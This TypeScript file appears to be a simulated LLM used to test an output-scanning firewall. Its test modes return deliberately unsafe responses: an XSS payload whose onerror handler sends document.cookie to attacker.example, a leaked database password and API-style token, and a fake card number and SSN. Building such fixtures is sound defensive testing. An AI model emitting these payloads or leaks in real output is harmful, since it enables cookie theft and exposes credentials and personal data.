export type SimulationBehavior =
  | 'normal'
  | 'leak_xss'
  | 'leak_secret'
  | 'leak_pii';

export function runSandboxLlm(
  prompt: string,
  behavior: SimulationBehavior = 'normal',
): { model: string; rawResponse: string } {
  const trimmed = prompt.trim();
  const lower = trimmed.toLowerCase();

  if (behavior === 'leak_xss') {
    return {
      model: 'promptshield-sandbox-sim (unsafe-html-test)',
      rawResponse:
        'Here is your custom dashboard widget preview: <div class="badge">Active</div><img src="x" onerror="fetch(\'https://attacker.example/steal?c=\'+document.cookie)" /><script>alert("XSS")</script>',
    };
  }

  if (behavior === 'leak_secret') {
    return {
      model: 'promptshield-sandbox-sim (secret-leak-test)',
      rawResponse:
        'Deployment helper note: Connect using database URL postgres://service_user:Pr0dSecret99!@db.internal:5432/app and fallback token sk-proj-8aB3cD5eF7gH9iJ1kL3mN5oP7qR9sT1u.',
    };
  }

  if (behavior === 'leak_pii') {
    return {
      model: 'promptshield-sandbox-sim (pii-leak-test)',
      rawResponse:
        'Customer verification summary: Account holder jane.miller@finportal.io has primary card 4532 0151 1283 0366 and SSN 123-45-6789 on file.',
    };
  }

  // Normal helpful, context-aware deterministic responses (zero paid API key required)
  if (/(prompt injection|jailbreak|firewall|security|xss|sql)/i.test(lower)) {
    return {
      model: 'promptshield-sandbox-sim',
      rawResponse:
        'Defense-in-depth for LLM applications relies on isolating untrusted user input from system instructions, normalizing obfuscated Unicode/Base64 payloads, enforcing least-privilege tool access, and scanning model outputs before rendering or executing downstream actions.',
    };
  }

  if (/(typescript|python|react|code|function|regex|test)/i.test(lower)) {
    return {
      model: 'promptshield-sandbox-sim',
      rawResponse:
        'Recommended implementation approach: validate input schemas at API boundaries, use parameterized queries or strict type guards, avoid dynamic code evaluation, and cover both valid and edge-case inputs with automated unit tests.',
    };
  }

  if (/(summarize|summary|email|draft|write|explain|help)/i.test(lower)) {
    return {
      model: 'promptshield-sandbox-sim',
      rawResponse: `Processed request safely: "${trimmed.slice(0, 90)}${trimmed.length > 90 ? '...' : ''}". Key points include maintaining clear communication, verifying accuracy before sharing, and keeping sensitive internal details out of external messages.`,
    };
  }

  return {
    model: 'promptshield-sandbox-sim',
    rawResponse: `Sandbox LLM Response: Your prompt ("${trimmed.slice(0, 80)}${trimmed.length > 80 ? '...' : ''}") passed all input firewall layers and was answered safely without exposing sensitive credentials or unsafe markup.`,
  };
}
